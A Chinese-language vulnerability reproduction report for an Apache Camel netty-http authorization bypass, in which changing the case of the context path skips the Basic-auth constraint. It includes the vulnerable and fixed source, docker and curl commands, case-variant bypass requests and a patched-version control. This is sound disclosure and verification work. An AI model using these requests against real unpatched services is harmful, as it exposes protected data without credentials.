# CVE-2026-80343 — Apache Camel `camel-netty-http` 安全约束绕过

| | |
|---|---|
| CVE | CVE-2026-80343（Apache 分配，2026-10-19 公开） |
| 标题 | Apache Camel: Camel-Netty-HTTP Security Constraint Bypass via Case-Sensitive Context-Path Matching |
| CWE | CWE-178 Improper Handling of Case Sensitivity |
| CVSS 3.1 | 8.2 `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:L/A:N` |
| 受影响 | Camel 4.0.0 ~ <4.18.5；4.19.0 ~ <4.22.1 |
| 已修复 | 4.18.5 / 4.22.1 / 4.23.0 |
| JIRA | [CAMEL-24412](https://issues.apache.org/jira/browse/CAMEL-24412) |
| 上游 PoC | <https://github.com/oscerd/CVE-2026-80343> |
| 引用 | [安全公告](https://camel.apache.org/security/CVE-2026-80343.html) |

## 结论

**已复现。** 不带任何凭据的 `GET /App/secret` 拿到 200 和受保护路由的正文，
而同一条路由的正规路径 `GET /app/secret` 返回 401。改用 4.22.1 重跑同样的请求，
两种大小写形式都返回 401。

一段话讲清机制：`camel-netty-http` 把请求派发到 endpoint 时用的是**大小写不敏感**
的 context-path 比较（`DefaultContextPathMatcher` 两边都 `toLowerCase`），
但 `HttpServerChannelHandler.extractTarget()` 剥掉 context-path 时用的是**原始
`String.startsWith`**，大小写敏感。两者不一致时，security constraint 拿到的是
一个**还带着 context-path** 的 target，配置里的 `/secret` 就匹配不上，约束被跳过，
而请求照样被派发到路由上。

## 1. 证据

代码级证据（不是推测），来自 4.22.0 的 sources jar：

```java
// HttpServerChannelHandler.extractTarget() -- camel-netty-http 4.22.0
if (path != null && target.startsWith(path)) {      // ← 原始比较，大小写敏感
    path = path.toLowerCase(Locale.US);             // ← 到这儿才开始忽略大小写
    String match = target.toLowerCase(Locale.US);
    if (match.startsWith(path)) {
        target = target.substring(path.length());    // ← 上面那关没过就永远不剥
    }
}
```

4.22.1 的修复（commit `ccd49cc50491`，backport 自 main 的 `9c18465443a0`）把整段换成
一次大小写不敏感比较，并补了 `NettyHttpBasicAuthConstraintCaseInsensitiveTest`，
注释写得很直白：

> the comparison must ignore case on the context-path, the same way consumer
> dispatch does (RestConsumerContextPathMatcher), so the security constraint is
> evaluated against the same normalized target the request is actually routed to

派发侧为什么会忽略大小写，也在源码里：

```java
// DefaultContextPathMatcher -- 派发用的匹配器
public DefaultContextPathMatcher(String path, boolean matchOnUriPrefix) {
    this.path = path.toLowerCase(Locale.US);
    ...
}
public boolean matches(String path) {
    path = path.toLowerCase(Locale.US);
    ... return path.startsWith(this.path);          // 两边都小写，大小写无关
}
```

两处判定规则不一致，就是漏洞本体。

## 2. 为什么要跑两个版本

只跑 4.22.0 说明不了问题：`/App/secret` 返回 200 也可能是因为这条路由压根没配约束。
所以 4.22.1 的对照镜像是**必须**的——同一份源码、同一个 Dockerfile，只换 jar。
对照镜像上 `/App/secret` 也必须 401，否则说明复现环境本身是错的。

`poc.py` 用 `--expect vulnerable|fixed` 切换"哪种结果算通过"，
两个镜像各自的预期结果都由同一个脚本断言，不靠事后改结论。

## 3. 环境

两个镜像，同一份源码构建，只差 `camel.version`：

| 镜像 | camel-netty-http | 用途 |
|---|---|---|
| `yixuan/camel-netty-http:4.22.0` | 4.22.0 | 漏洞版 |
| `yixuan/camel-netty-http:4.22.1` | 4.22.1 | 修复对照版 |

镜像内两个端口：`8080` 是 Spring Boot（上游 PoC 的 `/exploit/attack` 驱动端点），
`8081` 是真正被测的 netty-http consumer。

**与上游 Dockerfile 的差异，以及为什么改：** 上游只暴露 8080，攻击由容器内
`/exploit/attack` 发起，也就是应用自己连自己（127.0.0.1:8081）。那样抓到的包是
loopback 自发流量，不是攻击者流量。这里把 8081 也发布到宿主机，请求从宿主机发，
才能抓到真实的请求/响应。

## 4. 复现

```sh
# 起漏洞版 → 预期 PASS
./run.sh affected

# 起修复版 → 预期 PAPER-FIX-CONFIRMED
./run.sh fixed
```

手动形式：

```sh
docker run -d --name cve80343 -p 18080:8080 -p 18081:8081 \
    yixuan/camel-netty-http:4.22.0
python3 poc.py -t http://127.0.0.1:18081 --expect vulnerable
docker rm -f cve80343
```

裸 `curl` 也能直接看：

```sh
curl -i --noproxy '*' http://127.0.0.1:18081/app/secret   # 401
curl -i --noproxy '*' http://127.0.0.1:18081/App/secret   # 200 + PROTECTED-ADMIN-DATA
```

## 5. 断言与判定

`poc.py` 的每一行断言都落在证据上，不只看状态码：

| kind | 断言 | 为什么需要 |
|---|---|---|
| control | `/app/secret` 401 且 body 不含 `PROTECTED-ADMIN-DATA` | 证明约束真的在生效 |
| control | 该 401 带 `WWW-Authenticate: Basic` | 排掉"其实是 404 或代理返回的 401" |
| exploit | `/App/secret` 200 且 body 含 `PROTECTED-ADMIN-DATA` | 绕过成立 |
| exploit | `/APP/secret`、`/aPp/secret`、`/App/SECRET` 同样绕过 | 排掉单一字符串的巧合 |
| evidence | body 就是路由里那个常量 | 不是状态码推断，是拿到受保护内容 |

`REPRO_VERDICT`：
- 漏洞版 → `PASS`
- 修复版 → `PAPER-FIX-CONFIRMED`

## 6. 抓包

`evidence/` 下的 pcap 是宿主机 `dumpcap` 抓的真实流量（把容器 8081 发布到宿主端口，
从宿主机发起请求），不是容器内 loopback 自发流量，也不是手工构造的。

两个 pcap 的请求序列完全相同，只是响应码不同：

| pcap | `/app/secret` | `/App/secret` | `/APP/secret` | `/aPp/secret` | `/App/SECRET` |
|---|---|---|---|---|---|
| `CVE-2026-80343-affected.pcap` | 401 | **200** | **200** | **200** | **200** |
| `CVE-2026-80343-fixed.pcap` | 401 | 401 | 401 | 401 | 401 |

（pcap 里的 `/app/__capture_warmup__` 是 `run.sh` 用来确认抓包已真正开始的探测请求，
不是攻击本身。）

**抓包过程中遇到并修掉的两个坑**，都会让证据"看起来正常但其实是假的"：

1. **dumpcap 刚启动时抓不到包。** 它先打印 "Capturing on"，之后才开始真正留存数据包。
   同一组命令，一次只留下 6 个请求里的 2 个，另一次留下 **0 个**——0 个那个
   pcap 看起来像一个干净的"没有流量"的结果，而不是错误。
   现在 `run.sh` 会先发一个具名探测请求，并用 `tshark` 确认它确实进了文件，
   进不去就打印 WARNING 而不是把空 pcap 当证据交付。
2. **PoC 退出立刻停抓包会丢最后一个请求**（响应已经拿到，但还没落盘）。
   现在停止前会等到文件里出现全部 5 条攻击请求，不够就报 `WARNING: pcap is missing
   attack requests`。

## 6.1 交付物

```sh
dist/yixuan-camel-netty-http-4.22.0.tar          329M  漏洞版
dist/yixuan-camel-netty-http-4.22.0.tar.sha256
dist/yixuan-camel-netty-http-4.22.1.tar          329M  修复对照版
dist/yixuan-camel-netty-http-4.22.1.tar.sha256
```

校验（`sha256sum -c` 要读裸文件名，必须在 `dist/` 里跑）：

```sh
cd dist && for f in *.tar.sha256; do sha256sum -c "$f"; done
# yixuan-camel-netty-http-4.22.0.tar: OK
# yixuan-camel-netty-http-4.22.1.tar: OK
```

两个 tar 都用 `docker load` 载回并比对过镜像 ID：
`4.22.0 -> 46eec8becf46`、`4.22.1 -> 3fa0e7a6bf23`，与 `docker save` 之前一致。
载回后**实际起容器跑过一遍 PoC**（不是只看 load 成功），结论仍是 PASS。

## 7. 不声称 / 未验证

- **不是 RCE。** 这是授权绕过：无凭据读到了标为 protected 的路由。没有代码执行。
- **没有攻击认证本身。** 复现里的 authenticator 按设计拒绝一切凭据，
  所以任何凭据都不对——重点恰恰是改大小写之后**它根本没被调用**。
- **只覆盖 `securityConfiguration` 这一层。** 现实里在 Camel consumer 前面还有
  自己的鉴权（反代、Spring Security filter）的部署，不受这个绕过影响。
  公告给的临时缓解办法同样是"把授权放到 consumer 前面"。
- **真机/真部署未测。** 只在本地容器内验证。
- **Camel Quarkus 变体未构建。** 上游仓库给了 `camel-quarkus/`（CQ 3.29.0 /
  Camel 4.15.0），本次只跑 Spring Boot 变体；Quarkus 变体是同一处代码，未单独验证。
